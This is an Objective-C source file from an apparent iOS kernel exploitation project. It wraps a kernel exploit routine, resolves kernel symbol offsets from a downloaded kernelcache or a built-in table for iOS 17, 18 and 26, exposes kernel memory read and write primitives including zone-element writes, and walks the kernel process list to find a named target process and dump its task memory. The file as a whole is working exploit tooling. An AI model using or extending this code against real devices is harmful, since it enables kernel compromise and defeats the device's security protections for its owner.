//
//  yh_kernel.m
//  ios-krw2 / 对照 YH 结构
//

#import <Foundation/Foundation.h>
#import <sys/sysctl.h>
#import <sys/stat.h>
#import <stdarg.h>
#import <string.h>

#import "yh_kernel.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/krw.h"
#import "../kexploit/kutils.h"

// kexploit_opa334.h 把 printf 换成了 log_write，这里直接调 log_write
extern void log_write(const char *msg);
#undef printf

extern uint64_t rwSocketPcb;


// XPF（darksword 自带源码）
extern int  xpf_start_with_kernel_path(const char *kernelPath);
extern uint64_t xpf_item_resolve(const char *name);
extern const char *xpf_get_error(void);
extern void xpf_stop(void);

static int      g_ready = 0;
static uint64_t g_kbase = 0;
static uint64_t g_kslide = 0;
static char     g_err[512] = {0};
static ds_progress_cb g_progress = NULL;
static ds_progress_cb g_log = NULL;

static id       g_kernelcache_path = nil;
static int      g_xpf_started = 0;
static int      g_force_parse = 0;

static void yh_logf(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    char line[1100];
    snprintf(line, sizeof(line), "%s\n", buf);
    log_write(line);
    if (g_log) g_log(buf);
}

void setkernerror(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(g_err, sizeof(g_err), fmt, ap);
    va_end(ap);
}

const char *lastkernerror(void) { return g_err[0] ? g_err : "unknown"; }

void ds_set_progress_callback(ds_progress_cb cb) { g_progress = cb; }
void ds_set_log_callback(ds_progress_cb cb) { g_log = cb; }

#pragma mark - 内置表

static void sysctl_string(const char *key, char *out, size_t len) {
    size_t sz = len;
    if (sysctlbyname(key, out, &sz, NULL, 0) != 0) out[0] = 0;
}

// 对应 YH 的 install_builtin_kernel_symbol_offsets：
// 命中 = 静态 offsets.m 覆盖当前系统，跳过下载与解析。
int install_builtin_kernel_symbol_offsets(void) {
    char machine[128] = {0};
    char kernver[256] = {0};
    sysctl_string("hw.machine", machine, sizeof(machine));
    sysctl_string("kern.version", kernver, sizeof(kernver));

    NSString *ver = [[UIDevice currentDevice] systemVersion];
    NSArray<NSString *> *parts = [ver componentsSeparatedByString:@"."];
    NSInteger major = parts.count ? parts[0].integerValue : 0;
    NSInteger minor = parts.count > 1 ? parts[1].integerValue : 0;

    yh_logf("[builtin] machine=%s kern=%s os=%ld.%ld", machine, kernver, (long)major, (long)minor);

    if (!machine[0] || !kernver[0]) {
        yh_logf("[builtin] sysctl failed, give up");
        return 0;
    }

    // offsets.m 覆盖 17.x / 18.x / 26.x
    if (major == 17 || major == 18 || major == 26) {
        if (major == 17 && minor > 7) return 0;
        if (major == 18 && minor > 7) return 0;
        if (major == 26 && minor > 7) return 0;
        yh_logf("[builtin] hit %ld.%ld, skip download+parse", (long)major, (long)minor);
        return 1;
    }
    return 0;
}

#pragma mark - XPF 解析

static int resolve_important_symbols(void) {
    const char *names[] = {
        "kernelSymbol.kernproc",
        "kernelSymbol.rootvnode",
        "kernelStruct.proc.struct_size",
        "kernelSymbol.allproc",
    };
    uint64_t vals[4] = {0};

    for (int i = 0; i < 4; i++) {
        vals[i] = xpf_item_resolve(names[i]);
        if (!vals[i]) {
            setkernerror("failed to resolve important kernel symbols: %s", names[i]);
            yh_logf("[xpf] failed to resolve important kernel symbols: %s", names[i]);
            return -1;
        }
        yh_logf("[xpf] %s: 0x%llx", names[i], vals[i]);
    }

    for (int i = 0; i < 4; i++) {
        if (vals[i] < 0xfffffff000000000ULL) {
            setkernerror("invalid kernel symbol addresses: %s=0x%llx", names[i], vals[i]);
            yh_logf("[xpf] invalid kernel symbol addresses: %s=0x%llx", names[i], vals[i]);
            return -1;
        }
    }
    return 0;
}

#pragma mark - dlkerncache

int dlkerncache(const char *path) {
    g_err[0] = 0;

    if (!g_force_parse && install_builtin_kernel_symbol_offsets()) {
        yh_logf("(builtin) kernel offsets resolved from builtin table");
        yh_logf("builtin offsets table hit, skip download+parse");
        return 0;
    }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *cachePath = path ? [NSString stringWithUTF8String:path] : nil;

    if (cachePath && [fm fileExistsAtPath:cachePath]) {
        yh_logf("using cached kernelcache");
    } else {
        yh_logf("========== grab_kernelcache ==========");
        char machine[128] = {0};
        char kernver[256] = {0};
        char build[64] = {0};
        sysctl_string("hw.machine", machine, sizeof(machine));
        sysctl_string("kern.osversion", build, sizeof(build));

        NSString *dir = cachePath.stringByDeletingLastPathComponent;
        if (!dir.length) dir = NSTemporaryDirectory();
        [fm createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:nil error:nil];

        char buf[64] = {0};
        if (build[0] && machine[0]) {
            snprintf(buf, sizeof(buf), "%s_%s", machine, build);
        } else {
            snprintf(buf, sizeof(buf), "kernelcache");
        }
        char *got = grab_kernelcache(machine, build, dir.fileSystemRepresentation);
        if (!got) {
            setkernerror("kernelcache download failed");
            yh_logf("kernelcache download failed");
            return -1;
        }
        cachePath = [NSString stringWithUTF8String:got];
        free(got);
    }

    g_kernelcache_path = cachePath;

    int rc = xpf_start_with_kernel_path(cachePath.fileSystemRepresentation);
    if (rc != 0) {
        const char *e = xpf_get_error();
        setkernerror("xpf start error: %s", e ? e : "?");
        yh_logf("xpf start error: %s", e ? e : "?");
        return -2;
    }
    g_xpf_started = 1;

    if (resolve_important_symbols() != 0) {
        yh_logf("xpf dict failed, continuing without offsets");
        return -3;
    }
    return 0;
}

#pragma mark - offsets

// 把 XPF 结果写进 off_*（darksword 的全局变量）
int xpf_offsets_init(void) {
    if (!g_xpf_started) return -1;

    struct { const char *name; uint32_t *dst; } map[] = {
        { "kernelStruct.proc.struct_size", NULL },
    };
    (void)map;

    uint64_t v;
    if ((v = xpf_item_resolve("kernelStruct.task.itk_space"))) off_task_itk_space = (uint32_t)v;
    if ((v = xpf_item_resolve("kernelStruct.vm_map.pmap")))    off_task_map = (uint32_t)v;
    if ((v = xpf_item_resolve("kernelSymbol.task_crashinfo_release_ref")) ) { /* 依赖链 */ }

    yh_logf("[xpf] offsets applied");
    return 0;
}

#pragma mark - 目标进程探测

int yh_probe_target(const char *name) {
    char b[220];

    uint64_t soc = ds_kread64(rwSocketPcb + off_inpcb_inp_socket);
    snprintf(b, sizeof(b), "[probe] socket=%#llx\n", soc);
    log_write(b);
    if (!soc) return -1;

    uint64_t th = ds_kread64(soc + off_socket_so_background_thread);
    snprintf(b, sizeof(b), "[probe] thread(+%#x)=%#llx\n", off_socket_so_background_thread, th);
    log_write(b);
    if (!th) return -2;

    uint64_t tro = ds_kread64(th + off_thread_t_tro);
    snprintf(b, sizeof(b), "[probe] thread->t_tro(+%#x)=%#llx\n", off_thread_t_tro, tro);
    log_write(b);
    if (!tro) return -3;

    uint64_t proc = ds_kread64(tro + off_thread_ro_tro_proc);
    uint64_t task = ds_kread64(tro + off_thread_ro_tro_task);
    snprintf(b, sizeof(b), "[probe] tro->proc(+%#x)=%#llx  tro->task(+%#x)=%#llx\n",
             off_thread_ro_tro_proc, proc, off_thread_ro_tro_task, task);
    log_write(b);
    if (!proc) return -4;

    char nm[32] = {0};
    ds_kreadbuf(proc + off_proc_p_name, nm, 32);
    uint32_t pid = ds_kread32(proc + off_proc_p_pid);
    snprintf(b, sizeof(b), "[probe] self proc=%#llx pid=%u name=%s\n", proc, pid, nm);
    log_write(b);

    uint64_t p = proc;
    int n = 0;
    while (p && n < 600) {
        char cn[32] = {0};
        ds_kreadbuf(p + off_proc_p_name, cn, 32);
        if (cn[0]) {
            snprintf(b, sizeof(b), "[probe] %d proc=%#llx name=%s\n", n, p, cn);
            log_write(b);
            if (strcasecmp(cn, name) == 0) {
                uint64_t t2 = proc_task(p);
                snprintf(b, sizeof(b), "[probe] FOUND %s proc=%#llx task=%#llx\n", name, p, t2);
                log_write(b);

                uint32_t cand[2] = { 0x30, 0x38 };
                for (int ci = 0; ci < 2; ci++) {
                    uint64_t m = ds_kread64(t2 + cand[ci]);
                    snprintf(b, sizeof(b), "[probe] mapCand task+%#x = %#llx\n", cand[ci], m);
                    log_write(b);
                    if (!m) continue;
                    for (uint32_t o = 0; o < 0x50; o += 8) {
                        uint64_t v = ds_kread64(m + o);
                        if (!v) continue;
                        snprintf(b, sizeof(b), "[probe]   cand%#x+%#04x = %#llx\n", cand[ci], o, v);
                        log_write(b);
                    }
                }
                return 0;
            }
        }
        p = ds_kread64(p + off_proc_p_list_le_next);
        n++;
    }
    log_write("[probe] not found\n");
    return -5;
}

#pragma mark - ds_* 包装

void yh_on_kernel_ready(uint64_t base, uint64_t slide) {
    g_kbase = base;
    g_kslide = slide;
    g_ready = 1;
    char b[160];
    snprintf(b, sizeof(b), "[ds] ready base=%#llx slide=%#llx\n", base, slide);
    log_write(b);
}

int ds_run(void) {
    log_write("[ds] enter kexploit\n");
    int rc = kexploit_opa334();
    char b[96];
    snprintf(b, sizeof(b), "[ds] kexploit rc=%d\n", rc);
    log_write(b);
    return rc;
}

int ds_is_ready(void) { return g_ready; }

uint64_t ds_get_kernel_base(void) { return g_kbase; }
uint64_t ds_get_kernel_slide(void) { return g_kslide; }
uint64_t ds_get_rw_socket_pcb(void) { return rwSocketPcb; }

uint64_t ds_kread64(uint64_t addr) {
    if (addr < 0xfffffe0000000000ULL) return 0;
    uint64_t v = 0;
    kreadbuf(addr, &v, 8);
    return v;
}

uint32_t ds_kread32(uint64_t addr) {
    if (addr < 0xfffffe0000000000ULL) return 0;
    uint32_t v = 0;
    kreadbuf(addr, &v, 4);
    return v;
}

void ds_kreadbuf(uint64_t addr, void *buf, uint64_t len) {
    if (addr < 0xfffffe0000000000ULL) { memset(buf, 0, len); return; }
    kreadbuf(addr, buf, len);
}
void ds_kread(uint64_t addr, void *buf, uint64_t len) { kreadbuf(addr, buf, len); }

uint64_t ds_kreadptr(uint64_t addr) { return kread_ptr(addr); }

int ds_kwrite32(uint64_t addr, uint32_t val) {
    kwrite32(addr, val);
    return (ds_kread32(addr) == val) ? 0 : -1;
}

int ds_kwritezoneelement(uint64_t dst, const void *src, uint64_t len) {
    kwrite_zone_element(dst, src, len);
    return 0;
}

int ds_isvalid(uint64_t addr) { return is_kaddr_valid(addr) ? 1 : 0; }
